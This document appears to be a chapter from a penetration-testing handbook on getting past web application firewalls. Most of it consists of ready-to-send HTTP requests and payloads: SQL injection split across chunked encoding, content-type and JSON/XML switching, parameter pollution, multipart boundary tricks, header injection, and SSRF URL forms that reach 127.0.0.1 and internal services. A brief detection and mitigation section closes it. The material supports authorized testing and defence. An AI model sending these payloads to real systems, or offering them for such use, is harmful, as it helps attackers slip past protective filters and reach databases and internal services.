# Filter Circumvention Techniques

> **OWASP Mapping:** N/A -- Cross-cutting concern
> **OWASP Top 10:** N/A
> **CWE:** CWE-693 (Protection Mechanism Failure)
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

Filter circumvention operates at the protocol and request-structure level rather than at the payload level. While encoding and mutation modify the attack payload itself, filter circumvention exploits how WAFs and security filters parse HTTP requests, handle different content types, and process protocol-level features. These techniques target the impedance mismatch between the WAF's request parser and the backend application's parser.

Many WAFs are optimized for the most common request formats (URL-encoded form data, JSON bodies) and may have blind spots when requests use unusual content types, HTTP features, or protocol-level tricks. Identifying and exploiting these blind spots is often the most reliable path to WAF bypass.

---

## Technical Deep-Dive

### Blacklist vs Whitelist Filter Analysis

Before attempting bypass, determine the filter type:

**Blacklist filters** (block known-bad patterns):
- Block specific keywords, characters, or patterns
- Vulnerable to any pattern not in the blacklist
- Testing: send unusual but valid attack variants to find gaps

**Whitelist filters** (allow known-good patterns):
- Only accept input matching expected format
- Much harder to bypass
- Testing: find edge cases in the whitelist definition (e.g., regex anchoring errors, accepted character ranges)

**Analysis approach:**

```
1. Send normal input                      -> establishes baseline response
2. Send single special character (')      -> tests basic character filtering
3. Send a keyword (SELECT)               -> tests keyword filtering
4. Send keyword in context (1 UNION)     -> tests contextual detection
5. Send partial keyword (SELE)           -> determines if partial matches trigger
6. Send keyword in different case (select) -> tests case sensitivity
7. Send keyword with whitespace (S E L E C T) -> tests token parsing
```

### Content-Type Manipulation

WAFs often parse request bodies based on the Content-Type header. Changing the Content-Type can cause the WAF to parse the body incorrectly while the backend still processes it:

```http
# Standard form submission (WAF parses and inspects):
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=' OR 1=1--

# Multipart form-data (WAF may not inspect body as thoroughly):
POST /login HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="username"

admin
------WebKitFormBoundary
Content-Disposition: form-data; name="password"

' OR 1=1--
------WebKitFormBoundary--
```

```http
# JSON to XML conversion (if backend accepts both):
# Standard JSON (inspected by WAF):
POST /api/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":"' OR 1=1--"}

# XML alternative (WAF may not have XML parsing rules):
POST /api/login HTTP/1.1
Content-Type: application/xml

<?xml version="1.0"?>
<root>
  <username>admin</username>
  <password>' OR 1=1--</password>
</root>
```

```http
# Text/plain (some backends still parse form data):
POST /login HTTP/1.1
Content-Type: text/plain

username=admin&password=' OR 1=1--
```

### Chunked Transfer Encoding

Chunked encoding splits the request body into chunks. Some WAFs inspect each chunk individually rather than reassembling the full body:

```http
POST /search HTTP/1.1
Transfer-Encoding: chunked
Content-Type: application/x-www-form-urlencoded

4
q=1'
5
 UNIO
9
N SELECT
3
 1,
3
2,3
1
#
0

```

Each chunk is preceded by its length in hex. The WAF may see fragments like `q=1'`, ` UNIO`, `N SELECT` individually and not match them against its rules. The backend reassembles them into `q=1' UNION SELECT 1,2,3#`.

**Chunk size manipulation:**

```http
# Very small chunks (1 byte each):
1
U
1
N
1
I
1
O
1
N
0

```

**Chunked with chunk extensions (RFC 7230):**

```http
POST /search HTTP/1.1
Transfer-Encoding: chunked

4;ext=val
q=1'
5;ext=val
 UNIO
9;ext=val
N SELECT
0

```

### HTTP Parameter Pollution (HPP)

When duplicate parameters exist, different technologies handle them differently:

| Technology | Behavior for `?id=1&id=2` |
|------------|--------------------------|
| PHP/Apache | Last value (`id=2`) |
| ASP.NET/IIS | Comma-joined (`id=1,2`) |
| Python Flask | First value (`id=1`) |
| Java Servlet | First value (`id=1`) |
| Ruby on Rails | Last value (`id=2`) |
| Node.js Express | Array (`id=[1,2]`) |

**Exploitation examples:**

```
# WAF inspects first parameter, backend uses last (PHP):
GET /search?id=1&id=1' UNION SELECT 1,2,3--

# WAF inspects first, backend concatenates (ASP.NET):
GET /search?id=1 UNION/*&id=*/SELECT/*&id=*/1,2,3--
# Backend sees: id=1 UNION/*,*/SELECT/*,*/1,2,3--
# SQL parser ignores comments: 1 UNION SELECT 1,2,3--

# Parameter in URL vs body:
GET /search?id=1 HTTP/1.1       # WAF checks URL parameter
Content-Type: application/x-www-form-urlencoded

id=1' UNION SELECT 1,2,3--     # Backend may prefer body parameter
```

### JSON and XML Format Switching

#### JSON-Specific Bypasses

```json
// Unicode escape in JSON keys/values:
{"us\u0065rname": "admin", "password": "' OR 1=1--"}

// Duplicate keys (last one wins in most parsers):
{"username": "safe", "username": "admin' OR 1=1--"}

// Nested encoding in JSON:
{"query": "\u003cscript\u003ealert(1)\u003c/script\u003e"}

// JSON with comments (some parsers accept):
{"username": "admin"/* comment */, "password": "test"}
```

#### XML-Specific Bypasses

```xml
<!-- CDATA sections to wrap payloads: -->
<query><![CDATA[' OR 1=1--]]></query>

<!-- XML entities: -->
<query>&apos; OR 1=1--</query>

<!-- Parameter entities (XXE-style, in DOCTYPE): -->
<!DOCTYPE foo [<!ENTITY xxe "' OR 1=1--">]>
<query>&xxe;</query>

<!-- XML namespace confusion: -->
<foo:query xmlns:foo="http://example.com">' OR 1=1--</foo:query>
```

### Multipart Boundary Manipulation

The multipart boundary delimiter can be manipulated to confuse WAF parsers:

```http
# Unusual boundary characters:
Content-Type: multipart/form-data; boundary='----=_Part_123'

# Boundary with spaces (some parsers trim, others don't):
Content-Type: multipart/form-data; boundary= ----boundary

# Very long boundary:
Content-Type: multipart/form-data; boundary=AAAAAAAAA[...256 A's...]AAAAAA

# Boundary with quotes (optional per RFC):
Content-Type: multipart/form-data; boundary="----boundary"

# Mixed Content-Disposition capitalization:
content-disposition: form-data; name="field"
Content-DISPOSITION: form-data; name="field"

# Extra Content-Disposition parameters:
Content-Disposition: form-data; name="field"; filename=""; extra="param"

# Filename with payload (if WAF doesn't inspect filenames):
Content-Disposition: form-data; name="field"; filename="' OR 1=1--.txt"
```

### HTTP Method Override

Some frameworks support method override headers, allowing POST requests to be treated as PUT, PATCH, or DELETE:

```http
# Override via header:
POST /api/users/1 HTTP/1.1
X-HTTP-Method-Override: DELETE

# Override via header (alternative names):
POST /api/users/1 HTTP/1.1
X-Method-Override: PUT

POST /api/users/1 HTTP/1.1
X-HTTP-Method: PATCH

# Override via query parameter (Rails, some frameworks):
POST /api/users/1?_method=DELETE HTTP/1.1

# Override via form parameter:
POST /api/users/1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=DELETE&id=1
```

WAFs often have different rule sets for different HTTP methods. A WAF may strictly inspect POST bodies but not PUT or PATCH bodies.

### Request Body vs URL Parameter Bypass

Many WAFs inspect URL parameters more thoroughly than request bodies:

```http
# URL parameter (heavily inspected):
GET /search?q=' OR 1=1-- HTTP/1.1

# Move to POST body (may have different/fewer rules):
POST /search HTTP/1.1
Content-Type: application/x-www-form-urlencoded

q=' OR 1=1--

# Move to JSON body:
POST /search HTTP/1.1
Content-Type: application/json

{"q": "' OR 1=1--"}
```

### Line Terminator Differences

Different systems interpret line terminators differently:

```
\r\n  (CRLF, 0x0D 0x0A)  -- HTTP standard, Windows
\n    (LF, 0x0A)          -- Unix/Linux
\r    (CR, 0x0D)          -- Old Mac
\0    (NULL)              -- Can terminate parsing
```

**Exploitation:**

```http
# Header injection via non-standard line terminators:
GET /page HTTP/1.1\r
Host: target.com\r
X-Injected: header\n\nSMUGGLED BODY

# Some WAFs only split on \r\n; if backend accepts \n alone,
# headers after a bare \n may not be inspected
```

### IPv4/IPv6 Representation for SSRF Filter Bypass

When filters block specific IP addresses or ranges for SSRF prevention:

```
# Standard IPv4:
http://127.0.0.1/admin

# Decimal representation:
http://2130706433/admin          # 127*256^3 + 0*256^2 + 0*256 + 1

# Hex representation:
http://0x7f000001/admin

# Octal representation:
http://0177.0.0.01/admin

# Mixed notation:
http://0x7f.0.0.1/admin
http://127.0x0.0x0.1/admin

# IPv6 representations:
http://[::1]/admin
http://[0:0:0:0:0:0:0:1]/admin
http://[::ffff:127.0.0.1]/admin
http://[0000:0000:0000:0000:0000:0000:0000:0001]/admin

# IPv6 with zone ID:
http://[::1%25eth0]/admin

# DNS rebinding (point DNS to 127.0.0.1):
http://localtest.me/admin       # Resolves to 127.0.0.1
http://127.0.0.1.nip.io/admin   # nip.io wildcard DNS

# Enclosed alphanumeric:
http://①②⑦.⓪.⓪.①/admin       # Unicode numerals (rarely works)

# URL authority confusion:
http://evil.com@127.0.0.1/admin
http://127.0.0.1:80@evil.com/admin

# Schema variations:
gopher://127.0.0.1:25/          # If gopher is supported
dict://127.0.0.1:11211/          # Memcached via dict protocol
```

### Protocol-Level Tricks

#### HTTP/0.9

HTTP/0.9 has no headers, just a raw body response:

```
GET / HTTP/0.9\r\n\r\n
```

Some backends still support HTTP/0.9 but WAFs may not parse it.

#### Incomplete Headers

```http
# Missing Host header (HTTP/1.0 behavior):
GET /search?q=payload HTTP/1.0

# Absolute URL in request line:
GET http://target.com/search?q=payload HTTP/1.1

# Tab-separated headers (some servers accept):
Host:	target.com
```

### Using Allowed Domains/Paths to Bypass URL Filters

When WAFs allow specific domains or paths:

```
# Open redirect chaining:
https://allowed-domain.com/redirect?url=https://evil.com/payload

# Path confusion:
https://target.com/allowed/path/../../restricted/admin

# URL fragment abuse:
https://target.com/allowed#/../restricted

# Subdomain matching bypass:
# If filter allows *.target.com:
https://evil.target.com.attacker.com  # if attacker controls DNS
```

### Burp Suite Workflow

**Match-and-Replace Rules:**

1. Go to Proxy > Options > Match and Replace
2. Add rules to systematically inject bypass headers:

```
# Add method override header to all requests:
Type: Request header
Match: ^$
Replace: X-HTTP-Method-Override: PUT

# Change Content-Type:
Type: Request header
Match: Content-Type: application/x-www-form-urlencoded
Replace: Content-Type: multipart/form-data; boundary=----bypass

# Add chunked encoding:
Type: Request header
Match: ^$
Replace: Transfer-Encoding: chunked
```

**Intruder for Systematic Testing:**

1. Set payload position around the Content-Type value
2. Load a list of Content-Type values to test
3. Compare response lengths to identify which Content-Types bypass the WAF

---

## Detection & Mitigation Awareness

**Detection indicators:**

- Requests with unusual or mismatched Content-Type headers
- Chunked transfer encoding with very small chunk sizes
- Duplicate HTTP parameters with different values
- HTTP method override headers in requests
- Non-standard line terminators in headers
- Requests with unusual IP representations in URLs

**Effective mitigations:**

- Normalize all request formats before inspection (decode, reassemble chunks, resolve parameter precedence)
- Reject requests with ambiguous or conflicting headers
- Parse multipart boundaries strictly according to RFC
- Validate Content-Type matches expected format for each endpoint
- Inspect all parameter sources (URL, body, headers, cookies) uniformly
- Block or canonicalize alternative IP representations in URLs

---

## Cross-References

- [Encoding Bypass](encoding-bypass.md) -- Encoding techniques that complement protocol-level bypasses
- [Payload Mutation](payload-mutation.md) -- Payload-level techniques to combine with filter circumvention
- [HTTP Request Smuggling](../08-server-side-attacks/http-request-smuggling.md) -- Advanced protocol-level exploitation
- [HTTP/2 Smuggling Bypass](http2-smuggling-bypass.md) -- HTTP/2-specific protocol bypass techniques

---

## References

- CWE-693: https://cwe.mitre.org/data/definitions/693.html
- RFC 7230 (HTTP/1.1 Message Syntax): https://www.rfc-editor.org/rfc/rfc7230
- RFC 7578 (Multipart Form Data): https://www.rfc-editor.org/rfc/rfc7578
- HTTP Parameter Pollution: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution
- PayloadsAllTheThings - WAF Bypass: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/WAF%20Bypass/README.md
